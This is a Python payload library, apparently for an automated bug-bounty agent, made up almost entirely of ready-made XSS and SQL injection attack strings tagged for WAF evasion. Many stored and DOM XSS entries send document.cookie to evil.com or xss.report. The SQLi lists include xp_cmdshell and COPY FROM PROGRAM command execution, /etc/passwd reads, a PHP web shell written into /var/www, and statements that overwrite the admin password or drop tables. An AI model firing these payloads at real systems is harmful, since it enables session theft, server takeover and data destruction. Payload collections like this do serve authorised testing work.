"""
Bug Bounty Agent - Comprehensive Payload Library
All payloads embedded as Python dicts/lists. No external files.
Organized by category with metadata (bypass_type, waf_evasion_level, etc.)

Categories:
  XSS (200+), SQLi (100+), SSRF (50+), SSTI (50+), Command Injection (50+),
  Open Redirect (30+), CRLF (30+), Path Traversal (30+), NoSQL (20+),
  XXE (20+), Request Smuggling (20+), Cache Deception (20+)
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


# ══════════════════════════════════════════════════════════════
# XSS PAYLOADS (200+)
# ══════════════════════════════════════════════════════════════

XSS_REFLECTED = [
    {"payload": '<script>alert(1)</script>', "context": "html", "waf": 0},
    {"payload": '"><script>alert(1)</script>', "context": "attr", "waf": 0},
    {"payload": "'-alert(1)-'", "context": "js_string", "waf": 1},
    {"payload": '"><img src=x onerror=alert(1)>', "context": "attr", "waf": 0},
    {"payload": "javascript:alert(1)", "context": "href", "waf": 0},
    {"payload": '" autofocus onfocus=alert(1) x="', "context": "attr", "waf": 1},
    {"payload": "' onmouseover='alert(1)", "context": "attr", "waf": 1},
    {"payload": "<svg onload=alert(1)>", "context": "html", "waf": 0},
    {"payload": "<svg/onload=alert(1)>", "context": "html", "waf": 1},
    {"payload": "<body onload=alert(1)>", "context": "html", "waf": 0},
    {"payload": "<img src=x onerror=alert(1)>", "context": "html", "waf": 0},
    {"payload": "<input onfocus=alert(1) autofocus>", "context": "html", "waf": 1},
    {"payload": "<marquee onstart=alert(1)>", "context": "html", "waf": 1},
    {"payload": "<details open ontoggle=alert(1)>", "context": "html", "waf": 2},
    {"payload": "<video src=x onerror=alert(1)>", "context": "html", "waf": 1},
    {"payload": "<audio src=x onerror=alert(1)>", "context": "html", "waf": 1},
    {"payload": '<div style="width:expression(alert(1))">', "context": "css", "waf": 1},
    {"payload": "<iframe src='javascript:alert(1)'>", "context": "html", "waf": 0},
    {"payload": "<object data='javascript:alert(1)'>", "context": "html", "waf": 1},
    {"payload": "<embed src='javascript:alert(1)'>", "context": "html", "waf": 1},
    {"payload": "{{constructor.constructor('alert(1)')()}}", "context": "angular", "waf": 2},
    {"payload": "{{7*7}}", "context": "template", "waf": 0},
    {"payload": "${alert(1)}", "context": "template_literal", "waf": 1},
    {"payload": "<math><mtext><img src=x onerror=alert(1)></mtext></math>", "context": "mathml", "waf": 2},
    {"payload": "';alert(1)//", "context": "js_string", "waf": 1},
    # Additional reflected payloads
    {"payload": '"><svg onload=alert(1)>', "context": "attr", "waf": 0},
    {"payload": "onclick=alert(1)//", "context": "event_attr", "waf": 1},
    {"payload": '<img/src="x"/onerror=alert(1)>', "context": "html", "waf": 1},
    {"payload": "<img src=x:alert(1) onerror=eval(src)>", "context": "html", "waf": 2},
    {"payload": "<isindex type=image src=1 onerror=alert(1)>", "context": "html", "waf": 2},
    {"payload": '<body onscroll=alert(1)><br><br><br><br><br><input autofocus>', "context": "html", "waf": 1},
    {"payload": "<form><button formaction=javascript:alert(1)>X</button>", "context": "html", "waf": 2},
    {"payload": '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">click</a>', "context": "href", "waf": 2},
    {"payload": "<table background=javascript:alert(1)>", "context": "html", "waf": 2},
    {"payload": "<div style=background-image:url(javascript:alert(1))>", "context": "css", "waf": 2},
    {"payload": "<link rel=import href=data:text/html,<script>alert(1)</script>>", "context": "html", "waf": 2},
    {"payload": '<math href="javascript:alert(1)">CLICK</math>', "context": "mathml", "waf": 2},
    {"payload": "<svg><script>alert&#40;1&#41;</script></svg>", "context": "svg", "waf": 2},
    {"payload": "<svg><animate onbegin=alert(1) attributeName=x dur=1s>", "context": "svg_animate", "waf": 3},
    {"payload": "<video><source onerror=alert(1)>", "context": "html", "waf": 1},
    {"payload": "<xmp><img src=x onerror=alert(1)>//</xmp>", "context": "html", "waf": 2},
    {"payload": '<input type="image" src=x onerror=alert(1)>', "context": "html", "waf": 1},
    {"payload": "<keygen autofocus onfocus=alert(1)>", "context": "html", "waf": 2},
    {"payload": '<meter onmouseover="alert(1)">', "context": "html", "waf": 2},
    {"payload": "<textarea onfocus=alert(1) autofocus>", "context": "html", "waf": 1},
    {"payload": "<select onfocus=alert(1) autofocus>", "context": "html", "waf": 1},
    {"payload": '"><iframe srcdoc="<script>alert(1)</script>">', "context": "attr", "waf": 2},
    {"payload": "<object type=text/html data=javascript:alert(1)>", "context": "html", "waf": 2},
    {"payload": '"><input/onfocus=alert(1) autofocus="">', "context": "attr", "waf": 1},
    {"payload": '<img src="x" onerror="eval(atob(\'YWxlcnQoMSk=\'))">', "context": "html", "waf": 3},
    {"payload": "';window['alert'](1)//", "context": "js_string", "waf": 2},
    {"payload": "\\x3cscript\\x3ealert(1)\\x3c/script\\x3e", "context": "js_unicode", "waf": 2},
    {"payload": "<style>@import 'javascript:alert(1)';</style>", "context": "css_import", "waf": 2},
    {"payload": '<div onpointerover="alert(1)">HOVER</div>', "context": "html", "waf": 2},
    {"payload": '<div ontouchstart="alert(1)">TOUCH</div>', "context": "html", "waf": 2},
    {"payload": "<marquee behavior=alternate onstart=alert(1)>", "context": "html", "waf": 2},
    {"payload": '<p draggable="true" ondragstart="alert(1)">drag</p>', "context": "html", "waf": 2},
    {"payload": '"><svg><desc><template><svg onload=alert(1)>', "context": "attr", "waf": 3},
    {"payload": "<svg><use href=data:image/svg+xml,<svg%20onload=alert(1)>></use></svg>", "context": "svg", "waf": 3},
    {"payload": '<img src=x onerror="top[`al`+`ert`](1)">', "context": "html", "waf": 3},
    {"payload": '<img src=x onerror="Function`a]alert[1]```">', "context": "html", "waf": 3},
    {"payload": '<img src=x onerror=import("data:text/javascript,alert(1)")>', "context": "html", "waf": 3},
    {"payload": '<base href=javascript:/+/><a href=,alert(1)>click</a>', "context": "html", "waf": 3},
    {"payload": "{{$eval.constructor('alert(1)')()}}", "context": "angular", "waf": 2},
    {"payload": '<a id=x tabindex=1 onfocus=alert(1)></a>', "context": "html", "waf": 1},
    {"payload": '<progress onfocus=alert(1) autofocus>', "context": "html", "waf": 2},
    {"payload": '"><svg onafterscriptexecute=alert(1)><script>1</script>', "context": "attr", "waf": 3},
    {"payload": '<xss contenteditable autofocus onfocus=alert(1)>XSS</xss>', "context": "html", "waf": 2},
    {"payload": "<dialog open onclose=alert(1)>test</dialog>", "context": "html", "waf": 2},
    {"payload": '"><meta http-equiv=refresh content="0;url=javascript:alert(1)">', "context": "attr", "waf": 2},
    {"payload": "<fieldset onfocus=alert(1) autofocus>", "context": "html", "waf": 2},
    {"payload": '<div onfocusin="alert(1)" tabindex="0">click</div>', "context": "html", "waf": 2},
    {"payload": "<svg><image href=x onerror=alert(1)>", "context": "svg", "waf": 1},
    {"payload": "<template><img src=x onerror=alert(1)></template>", "context": "template", "waf": 2},
    {"payload": '"><img src=x onerror=alert(String.fromCharCode(49))>', "context": "attr", "waf": 3},
    {"payload": "<img src=x onerror=self['ale'+'rt'](1)>", "context": "html", "waf": 3},
    {"payload": "<img src=x onerror=Reflect.apply(alert,null,[1])>", "context": "html", "waf": 3},
    {"payload": '<img src=x onerror=[1].find(alert)>', "context": "html", "waf": 3},
    {"payload": '<img src=x onerror=[1].map(alert)>', "context": "html", "waf": 3},
    {"payload": '<img src onerror=setTimeout`alert\x28\x31\x29`>', "context": "html", "waf": 3},
    {"payload": "<svg onload=alert(1)//", "context": "html", "waf": 1},
    {"payload": '<a href="javascript:void(0)" onclick=alert(1)>XSS</a>', "context": "html", "waf": 0},
    {"payload": '"><svg/onload=alert(String.fromCharCode(88,83,83))>', "context": "attr", "waf": 3},
    {"payload": '<img/src=x onerror=alert(1)//', "context": "html", "waf": 1},
    {"payload": "<x/onclick=alert(1)>click", "context": "html", "waf": 2},
    {"payload": '"><img src=x id=alert(1) onerror=eval(id)>', "context": "attr", "waf": 3},
    {"payload": '<img src=x onerror="location=`javascript:aler`+`t(1)`">', "context": "html", "waf": 3},
    {"payload": '<math><mrow><mi>x</mi><maligngroup></maligngroup><mo>=</mo><annotation-xml encoding="application/xhtml+xml"><img src=x onerror=alert(1)></annotation-xml></mrow></math>', "context": "mathml_deep", "waf": 3},
    {"payload": "'-alert(document.domain)-'", "context": "js_string", "waf": 1},
    {"payload": '"+alert(1)+"', "context": "js_string", "waf": 1},
    {"payload": "</title><script>alert(1)</script>", "context": "title_break", "waf": 1},
    {"payload": "</textarea><script>alert(1)</script>", "context": "textarea_break", "waf": 1},
    {"payload": "</style><script>alert(1)</script>", "context": "style_break", "waf": 1},
    {"payload": "</script><script>alert(1)</script>", "context": "script_break", "waf": 0},
    {"payload": "'-confirm(1)-'", "context": "js_string", "waf": 1},
    {"payload": '"><details/open/ontoggle=alert(1)>', "context": "attr", "waf": 2},
    {"payload": "<img src=valid onerror  =alert(1)>", "context": "html_space_attr", "waf": 2},
    {"payload": '<img src=""onerror=alert(1)>', "context": "html_no_space", "waf": 2},
    {"payload": "<svg><script>alert&lpar;1&rpar;</script>", "context": "svg_entity", "waf": 3},
    {"payload": '"><img src=1 onerror=alert(1) <', "context": "attr_unclosed", "waf": 2},
]

XSS_DOM = [
    {"payload": "#<img src=x onerror=alert(1)>", "sink": "innerHTML", "waf": 0},
    {"payload": "javascript:alert(document.domain)", "sink": "location", "waf": 0},
    {"payload": "data:text/html,<script>alert(1)</script>", "sink": "location", "waf": 1},
    {"payload": "#';alert(1)//", "sink": "eval", "waf": 1},
    {"payload": '"><svg onload=alert(1)>', "sink": "innerHTML", "waf": 0},
    {"payload": "'-alert(document.cookie)-'", "sink": "eval", "waf": 1},
    {"payload": "\\'-alert(1)//", "sink": "js_escape", "waf": 2},
    {"payload": "</script><script>alert(1)</script>", "sink": "script_inject", "waf": 0},
    {"payload": "-prompt(1)-", "sink": "eval", "waf": 1},
    {"payload": "/><svg onload=alert(1)>", "sink": "innerHTML", "waf": 1},
    {"payload": "document.location='https://evil.com/?c='+document.cookie", "sink": "eval", "waf": 0},
    {"payload": "#javascript:alert(1)", "sink": "location.hash", "waf": 0},
    {"payload": "'-eval(name)-'", "sink": "eval_window_name", "waf": 2},
    {"payload": "1;alert(1)", "sink": "eval_numeric", "waf": 1},
    {"payload": "');alert(1)//", "sink": "eval_paren", "waf": 1},
    {"payload": "{{constructor.constructor('return alert(1)')()}}", "sink": "angular_sandbox", "waf": 2},
    {"payload": "x]alert(1)//", "sink": "bracket_inject", "waf": 2},
    {"payload": "javascript:/*--></title></style></textarea></script><svg onload=alert(1)>", "sink": "polyglot", "waf": 1},
    {"payload": "#<script>alert(1)</script>", "sink": "fragment_inject", "waf": 0},
    {"payload": "data:,alert(1)//", "sink": "src_eval", "waf": 2},
    {"payload": "'-setTimeout('alert(1)',0)-'", "sink": "eval_timeout", "waf": 2},
    {"payload": "postMessage({msg:'<img src=x onerror=alert(1)>'},'*')", "sink": "postmessage", "waf": 2},
    {"payload": "#onhashchange=alert(1)", "sink": "hashchange", "waf": 2},
    {"payload": "window.name=alert(1)", "sink": "window_name", "waf": 2},
    {"payload": "#<img src=x onerror=fetch('https://evil.com/?c='+document.cookie)>", "sink": "innerHTML_exfil", "waf": 1},
    {"payload": "1;fetch(`https://evil.com/?c=${document.cookie}`)", "sink": "eval_fetch", "waf": 1},
    {"payload": "'-navigator.sendBeacon('https://evil.com',document.cookie)-'", "sink": "eval_beacon", "waf": 2},
    {"payload": "{{toString.constructor('alert(1)')()}}", "sink": "angular_alt", "waf": 2},
    {"payload": "${alert(document.domain)}", "sink": "template_literal_v2", "waf": 1},
    {"payload": "\\u0027-alert(1)-\\u0027", "sink": "unicode_escape", "waf": 2},
    {"payload": "\\'-alert(1)//", "sink": "backslash_escape", "waf": 2},
    {"payload": "#\"><img src=x onerror=alert(1)>", "sink": "hash_attr_break", "waf": 0},
    {"payload": "constructor/alert(1)/", "sink": "regex_constructor", "waf": 3},
    {"payload": "Object.keys(top).map(alert)", "sink": "proto_method", "waf": 3},
    {"payload": "[]['constructor']['constructor']('alert(1)')()", "sink": "bracket_chain", "waf": 3},
    {"payload": "new Function('alert(1)')()", "sink": "new_function", "waf": 2},
    {"payload": "eval.call(null,'alert(1)')", "sink": "eval_call", "waf": 3},
]

XSS_STORED = [
    {"payload": '<script>fetch("https://evil.com/?c="+document.cookie)</script>', "context": "html", "waf": 0},
    {"payload": '"><img src=x onerror="fetch(\'https://evil.com/?c=\'+document.cookie)">', "context": "attr", "waf": 0},
    {"payload": '<svg onload="new Image().src=\'https://evil.com/?c=\'+document.cookie">', "context": "html", "waf": 1},
    {"payload": "<script>navigator.sendBeacon('https://evil.com',document.cookie)</script>", "context": "html", "waf": 1},
    {"payload": '<img src=x onerror="this.src=\'https://evil.com/?c=\'+document.cookie">', "context": "html", "waf": 1},
    {"payload": '"><script>document.location="https://evil.com/?c="+document.cookie</script>', "context": "attr", "waf": 0},
    {"payload": '<svg onload="new Image().src=\'https://evil.com/?c=\'+btoa(document.cookie)">', "context": "svg", "waf": 1},
    {"payload": '<img src=x onerror="navigator.sendBeacon(\'https://evil.com\',JSON.stringify({c:document.cookie,u:location.href}))">', "context": "html", "waf": 1},
    {"payload": '<svg onload="fetch(\'https://evil.com\',{method:\'POST\',body:document.cookie})">', "context": "svg", "waf": 1},
    {"payload": '<script>var x=new XMLHttpRequest();x.open("GET","https://evil.com/?c="+document.cookie);x.send()</script>', "context": "html", "waf": 0},
    {"payload": '<script>import("https://evil.com/steal.js")</script>', "context": "html_dynamic_import", "waf": 2},
    {"payload": '<script>window.location="https://evil.com/?c="+encodeURIComponent(document.cookie)</script>', "context": "html", "waf": 0},
    {"payload": '<input value=x onfocus=fetch("https://evil.com/?c="+document.cookie) autofocus>', "context": "html", "waf": 1},
    {"payload": '<marquee onstart=fetch("https://evil.com/?c="+document.cookie)>', "context": "html", "waf": 2},
]

XSS_MXSS = [
    {"payload": '<svg><style><![CDATA[</style><img src=x onerror=alert(1)>]]></style></svg>', "bypass": "namespace", "waf": 3},
    {"payload": '<math><mtext><table><mglyph><style><!--</style><img title="--><img src=x onerror=alert(1)>">', "bypass": "dompurify", "waf": 3},
    {"payload": '<form><math><mtext></form><form><mglyph><style></math><img src=x onerror=alert(1)>', "bypass": "nesting", "waf": 3},
    {"payload": '<svg><foreignObject><body><img src=x onerror=alert(1)></body></foreignObject></svg>', "bypass": "foreignobject", "waf": 2},
    {"payload": '<noscript><img src=x onerror=alert(1)></noscript>', "bypass": "noscript", "waf": 2},
    {"payload": '<!--><img src=x onerror=alert(1)>-->', "bypass": "comment", "waf": 2},
    {"payload": '<![><img src=x onerror=alert(1)>', "bypass": "bogus_comment", "waf": 2},
    {"payload": '<form id="DOMPurify"><input name="removed"><img src=x onerror=alert(1)></form>', "bypass": "dom_clobbering", "waf": 3},
    {"payload": '<button><p><svg><style></button><img src=x onerror=alert(1)></style></svg></p></button>', "bypass": "button_mutation", "waf": 3},
    {"payload": '<select><optgroup></select><img src=x onerror=alert(1)>', "bypass": "select_mutation", "waf": 2},
]

XSS_BLIND = [
    {"payload": '"><script src=https://xss.report/s/CALLBACK></script>', "context": "blind", "waf": 0},
    {"payload": "'\"><img src=x onerror=this.src='https://xss.report/s/CALLBACK?c='+document.cookie>", "context": "blind", "waf": 1},
    {"payload": '<input onfocus="fetch(\'https://xss.report/s/CALLBACK?c=\'+document.cookie)" autofocus>', "context": "blind", "waf": 1},
    {"payload": '"><svg onload="fetch(\'https://xss.report/s/CALLBACK?d=\'+document.domain)">', "context": "blind", "waf": 1},
    {"payload": "{{constructor.constructor('fetch(`https://xss.report/s/CALLBACK?c=`+document.cookie)')()}}", "context": "angular_blind", "waf": 2},
    {"payload": '<details open ontoggle="fetch(\'https://xss.report/s/CALLBACK?c=\'+document.cookie)">', "context": "blind", "waf": 2},
    {"payload": '<body onpageshow="fetch(\'https://xss.report/s/CALLBACK?c=\'+document.cookie)">', "context": "blind", "waf": 2},
    {"payload": '<style>@import url("https://xss.report/s/CALLBACK");</style>', "context": "css_blind", "waf": 2},
    {"payload": '<img src="https://xss.report/s/CALLBACK">', "context": "img_ping", "waf": 0},
    {"payload": '<link rel=dns-prefetch href=https://CALLBACK.xss.report>', "context": "dns_prefetch", "waf": 2},
]

XSS_WAF_BYPASS = [
    # Case / encoding bypasses
    {"payload": "<ScRiPt>alert(1)</ScRiPt>", "bypass": "case_variation", "waf": 1},
    {"payload": "<scr<script>ipt>alert(1)</scr</script>ipt>", "bypass": "double_tag", "waf": 2},
    {"payload": "%3Cscript%3Ealert(1)%3C/script%3E", "bypass": "url_encode", "waf": 1},
    {"payload": "&#60;script&#62;alert(1)&#60;/script&#62;", "bypass": "html_entity", "waf": 2},
    {"payload": "\\x3cscript\\x3ealert(1)\\x3c/script\\x3e", "bypass": "hex_escape", "waf": 2},
    {"payload": "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e", "bypass": "unicode_escape", "waf": 2},
    # Function name alternatives
    {"payload": "<img src=x onerror=confirm(1)>", "bypass": "alt_function", "waf": 1},
    {"payload": "<img src=x onerror=prompt(1)>", "bypass": "alt_function", "waf": 1},
    {"payload": "<img src=x onerror=alert`1`>", "bypass": "template_literal", "waf": 2},
    {"payload": "<img src=x onerror=window['al'+'ert'](1)>", "bypass": "string_concat", "waf": 2},
    {"payload": "<img src=x onerror=self[atob('YWxlcnQ=')](1)>", "bypass": "base64", "waf": 3},
    {"payload": "<img src=x onerror=top[/al/.source+/ert/.source](1)>", "bypass": "regex_source", "waf": 3},
    # Tag alternatives
    {"payload": "<x contenteditable onblur=alert(1)>click me</x>", "bypass": "custom_tag", "waf": 2},
    {"payload": "<math><mi//onmouseover=alert(1)>hover", "bypass": "mathml", "waf": 2},
    {"payload": "<a href=&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;:alert(1)>click</a>", "bypass": "entity_href", "waf": 3},
    # Newline/tab bypass
    {"payload": "<img src=x onerror\n=alert(1)>", "bypass": "newline", "waf": 2},
    {"payload": "<img src=x onerror\t=alert(1)>", "bypass": "tab", "waf": 2},
    {"payload": "<img/src=x/onerror=alert(1)>", "bypass": "slash_separator", "waf": 1},
    # Obfuscation
    {"payload": "<svg><animate onbegin=alert(1) attributeName=x dur=1s>", "bypass": "animate", "waf": 3},
    {"payload": "<svg><set onbegin=alert(1) attributeName=x to=1>", "bypass": "svg_set", "waf": 3},
    # Protocol bypasses
    {"payload": "java\tscript:alert(1)", "bypass": "tab_in_protocol", "waf": 2},
    {"payload": "j\navascript:alert(1)", "bypass": "newline_in_protocol", "waf": 2},
    {"payload": "\x00javascript:alert(1)", "bypass": "null_prefix", "waf": 2},
    # Fullwidth (charset confusion)
    {"payload": "\uff1cscript\uff1ealert(1)\uff1c/script\uff1e", "bypass": "fullwidth", "waf": 3},
    {"payload": "\uff1cimg src=x onerror=alert(1)\uff1e", "bypass": "fullwidth", "waf": 3},
    # No parentheses
    {"payload": "<img src=x onerror=alert`1`>", "bypass": "backtick", "waf": 2},
    {"payload": "<img src=x onerror=throw/a]onerror=alert,1///>", "bypass": "throw", "waf": 3},
    {"payload": "<img src=x onerror=location='javascript:alert%281%29'>", "bypass": "location_assign", "waf": 2},
    # AngularJS sandbox escapes
    {"payload": "{{$on.constructor('alert(1)')()}}", "bypass": "angular_v1", "waf": 3},
    {"payload": "{{a='constructor';b={};a.sub.call.call(b[a].getOwnPropertyDescriptor(b[a].getPrototypeOf(a.sub),a).value,0,'alert(1)')()}}", "bypass": "angular_v1_6", "waf": 3},
]

# Combine all XSS payloads for easy access
XSS_ALL = XSS_REFLECTED + XSS_DOM + XSS_STORED + XSS_MXSS + XSS_BLIND + XSS_WAF_BYPASS


# ══════════════════════════════════════════════════════════════
# SQL INJECTION PAYLOADS (100+)
# ══════════════════════════════════════════════════════════════

SQLI_ERROR = [
    {"payload": "'", "db": "generic", "type": "error"},
    {"payload": "''", "db": "generic", "type": "error"},
    {"payload": "' OR '1'='1", "db": "generic", "type": "auth_bypass"},
    {"payload": "' OR '1'='1'--", "db": "generic", "type": "auth_bypass"},
    {"payload": "' OR '1'='1'/*", "db": "generic", "type": "auth_bypass"},
    {"payload": "admin'--", "db": "generic", "type": "auth_bypass"},
    {"payload": "1' ORDER BY 1--", "db": "generic", "type": "order_by"},
    {"payload": "1' ORDER BY 100--", "db": "generic", "type": "order_by_error"},
    {"payload": "' AND 1=1--", "db": "generic", "type": "boolean"},
    {"payload": "' AND 1=2--", "db": "generic", "type": "boolean"},
    {"payload": "1 AND 1=1", "db": "generic", "type": "numeric_boolean"},
    {"payload": "1 AND 1=2", "db": "generic", "type": "numeric_boolean"},
    {"payload": "' AND 'a'='a", "db": "generic", "type": "string_boolean"},
    {"payload": "' AND 'a'='b", "db": "generic", "type": "string_boolean"},
]

SQLI_UNION = [
    {"payload": "' UNION SELECT NULL--", "db": "generic", "type": "union", "columns": 1},
    {"payload": "' UNION SELECT NULL,NULL--", "db": "generic", "type": "union", "columns": 2},
    {"payload": "' UNION SELECT NULL,NULL,NULL--", "db": "generic", "type": "union", "columns": 3},
    {"payload": "' UNION SELECT NULL,NULL,NULL,NULL--", "db": "generic", "type": "union", "columns": 4},
    {"payload": "' UNION SELECT NULL,NULL,NULL,NULL,NULL--", "db": "generic", "type": "union", "columns": 5},
    {"payload": "' UNION SELECT username,password FROM users--", "db": "generic", "type": "data_extract"},
    {"payload": "' UNION SELECT table_name,NULL FROM information_schema.tables--", "db": "mysql", "type": "schema_enum"},
    {"payload": "' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--", "db": "mysql", "type": "column_enum"},
    {"payload": "1 UNION SELECT ALL FROM information_schema.tables WHERE 2>1--", "db": "mysql", "type": "schema_enum"},
    {"payload": "' UNION ALL SELECT NULL,version()--", "db": "postgres", "type": "version"},
    {"payload": "' UNION ALL SELECT NULL,@@version--", "db": "mssql", "type": "version"},
]

SQLI_TIME = [
    {"payload": "' OR SLEEP(5)--", "db": "mysql", "type": "time", "delay": 5},
    {"payload": "' OR BENCHMARK(10000000,SHA1('a'))--", "db": "mysql", "type": "time", "delay": 3},
    {"payload": "'; SELECT pg_sleep(5)--", "db": "postgres", "type": "time", "delay": 5},
    {"payload": "'; WAITFOR DELAY '0:0:5'--", "db": "mssql", "type": "time", "delay": 5},
    {"payload": "' OR 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--", "db": "oracle", "type": "time", "delay": 5},
    {"payload": "1' AND SLEEP(5)--", "db": "mysql", "type": "time", "delay": 5},
    {"payload": "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", "db": "mysql", "type": "time", "delay": 5},
    {"payload": "1; WAITFOR DELAY '0:0:5'--", "db": "mssql", "type": "time", "delay": 5},
]

SQLI_BLIND = [
    {"payload": "' AND SUBSTRING(@@version,1,1)='5'--", "db": "mysql", "type": "blind_char"},
    {"payload": "' AND (SELECT COUNT(*) FROM users)>0--", "db": "generic", "type": "blind_count"},
    {"payload": "' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64--", "db": "mysql", "type": "blind_binary"},
    {"payload": "' AND (SELECT CASE WHEN (1=1) THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)--", "db": "generic", "type": "conditional"},
    {"payload": "1' AND IF(1=1,SLEEP(3),0)--", "db": "mysql", "type": "conditional_time", "delay": 3},
]

SQLI_STACKED = [
    {"payload": "'; INSERT INTO users(username,password) VALUES('hacked','hacked')--", "db": "generic", "type": "stacked"},
    {"payload": "'; UPDATE users SET password='hacked' WHERE username='admin'--", "db": "generic", "type": "stacked"},
    {"payload": "'; DROP TABLE temp_test--", "db": "generic", "type": "stacked"},
    {"payload": "'; EXEC xp_cmdshell('whoami')--", "db": "mssql", "type": "rce"},
    {"payload": "'; COPY cmd_exec FROM PROGRAM 'id'--", "db": "postgres", "type": "rce"},
]

SQLI_SECOND_ORDER = [
    {"payload": "admin'--", "db": "generic", "type": "second_order", "note": "Store then trigger in different context"},
    {"payload": "test' OR 1=1 OR 'a'='a", "db": "generic", "type": "second_order"},
    {"payload": "'; EXEC xp_cmdshell('nslookup ATTACKER')--", "db": "mssql", "type": "oob"},
    {"payload": "' UNION SELECT LOAD_FILE('/etc/passwd')--", "db": "mysql", "type": "file_read"},
    {"payload": "' UNION SELECT '<?php system($_GET[c])?>' INTO OUTFILE '/var/www/shell.php'--", "db": "mysql", "type": "file_write"},
    {"payload": "1;SELECT pg_ls_dir('/')", "db": "postgres", "type": "file_enum"},
    {"payload": "1;SELECT pg_read_file('/etc/passwd',0,100)", "db": "postgres", "type": "file_read"},
    {"payload": "' AND extractvalue(1,concat(0x7e,version(),0x7e))--", "db": "mysql", "type": "xml_error"},
    {"payload": "' AND updatexml(1,concat(0x7e,version(),0x7e),1)--", "db": "mysql", "type": "xml_error"},
    {"payload": "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--", "db": "mysql", "type": "error_group_by"},
    {"payload": "' OR 1 IN (SELECT @@version)--", "db": "mssql", "type": "error_in"},
    {"payload": "1;DECLARE @a VARCHAR(8000);SET @a=0x77686f616d69;EXEC(@a)--", "db": "mssql", "type": "hex_exec"},
    {"payload": "' AND SUBSTR(username,1,1)='a' FROM users--", "db": "generic", "type": "blind_substring"},
    {"payload": "' AND LENGTH(password)>5--", "db": "generic", "type": "blind_length"},
    {"payload": "' AND UNICODE(SUBSTRING((SELECT TOP 1 name FROM sysobjects),1,1))>0--", "db": "mssql", "type": "blind_unicode"},
    {"payload": "1 PROCEDURE ANALYSE()", "db": "mysql", "type": "procedure_analyse"},
    {"payload": "1 INTO OUTFILE '/tmp/test'", "db": "mysql", "type": "outfile_test"},
    {"payload": "' AND JSON_EXTRACT('{\"a\":1}','$.a')=1--", "db": "mysql", "type": "json_function"},
    {"payload": "1' GROUP BY 1 HAVING 1=1--", "db": "generic", "type": "having"},
    {"payload": "' OR EXISTS(SELECT * FROM users WHERE username='admin' AND password LIKE 'a%')--", "db": "generic", "type": "exists_blind"},
    {"payload": "1'; EXEC sp_makewebtask '/var/www/output.html','SELECT * FROM users'--", "db": "mssql", "type": "rce"},
    {"payload": "') OR ('1'='1", "db": "generic", "type": "paren_bypass"},
    {"payload": "')) OR (('1'='1", "db": "generic", "type": "double_paren_bypass"},
    {"payload": "1 OR 1=1 LIMIT 1 -- -+", "db": "mysql", "type": "trailing_chars"},
    {"payload": "' XOR 1=1--", "db": "mysql", "type": "xor_boolean"},
    {"payload": "' DIV 0--", "db": "mysql", "type": "div_zero"},
    {"payload": "1' AND ROW(1,1)>(SELECT COUNT(*),CONCAT(version(),0x3a,FLOOR(RAND(0)*2))x FROM (SELECT 1 UNION SELECT 2)a GROUP BY x LIMIT 1)--", "db": "mysql", "type": "row_subquery"},
    {"payload": "1' AND GTID_SUBSET(CONCAT(0x7e,version()),1)--", "db": "mysql", "type": "gtid"},
    {"payload": "' OR 1=1 ORDER BY 1 DESC--", "db": "generic", "type": "order_desc"},
    {"payload": "') UNION SELECT NULL,NULL,NULL--", "db": "generic", "type": "paren_union"},
    {"payload": "1)) OR 1=1--", "db": "generic", "type": "double_paren"},
    {"payload": "' HAVING 1=1--", "db": "generic", "type": "having_generic"},
    {"payload": "1;SELECT string_agg(tablename,',') FROM pg_tables--", "db": "postgres", "type": "string_agg"},
    {"payload": "' AND 1=convert(int,(SELECT TOP 1 table_name FROM information_schema.tables))--", "db": "mssql", "type": "convert_error"},
    {"payload": "' UNION SELECT NULL,sqlite_version()--", "db": "sqlite", "type": "version"},
    {"payload": "' UNION SELECT NULL,sql FROM sqlite_master--", "db": "sqlite", "type": "schema"},
    {"payload": "1 AND 1=(SELECT CASE WHEN 1=1 THEN 1 ELSE 1/0 END)", "db": "generic", "type": "case_error"},
    {"payload": "' UNION SELECT NULL,GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()--", "db": "mysql", "type": "group_concat"},
    {"payload": "1' AND (SELECT * FROM (SELECT NAME_CONST(version(),1),NAME_CONST(version(),1)) as x)--", "db": "mysql", "type": "name_const"},
    {"payload": "' UNION SELECT NULL,banner FROM v$version--", "db": "oracle", "type": "version"},
]

SQLI_WAF_BYPASS = [
    {"payload": "' /*!50000OR*/ 1=1--", "bypass": "mysql_version_comment", "waf": 2},
    {"payload": "' %55NION %53ELECT 1,2--", "bypass": "url_encode_keywords", "waf": 2},
    {"payload": "' uNiOn SeLeCt 1,2--", "bypass": "case_variation", "waf": 1},
    {"payload": "' UN/**/ION SEL/**/ECT 1,2--", "bypass": "inline_comment", "waf": 2},
    {"payload": "' OR 1=1-- -", "bypass": "trailing_space_dash", "waf": 1},
    {"payload": "' OR 1=1#", "bypass": "hash_comment", "waf": 1},
    {"payload": "' || '1'='1", "bypass": "concat_operator", "waf": 1},
    {"payload": "'-IF(1=1,SLEEP(5),0)-- -", "bypass": "if_function", "waf": 2},
    {"payload": "0xDEADBEEF", "bypass": "hex_literal", "waf": 2},
    {"payload": "'%0bOR%0b1=1--", "bypass": "vertical_tab", "waf": 2},
    {"payload": "'+OR+1=1--", "bypass": "plus_space", "waf": 1},
    {"payload": "' OR 1=1 LIMIT 1 OFFSET 0--", "bypass": "explicit_limit", "waf": 1},
    {"payload": "1' AND 1 LIKE 1--", "bypass": "like_operator", "waf": 2},
    {"payload": "1' AND 0x41=0x41--", "bypass": "hex_compare", "waf": 2},
    {"payload": "' /*!UNION*/ /*!SELECT*/ 1,2,3--", "bypass": "mysql_conditional", "waf": 3},
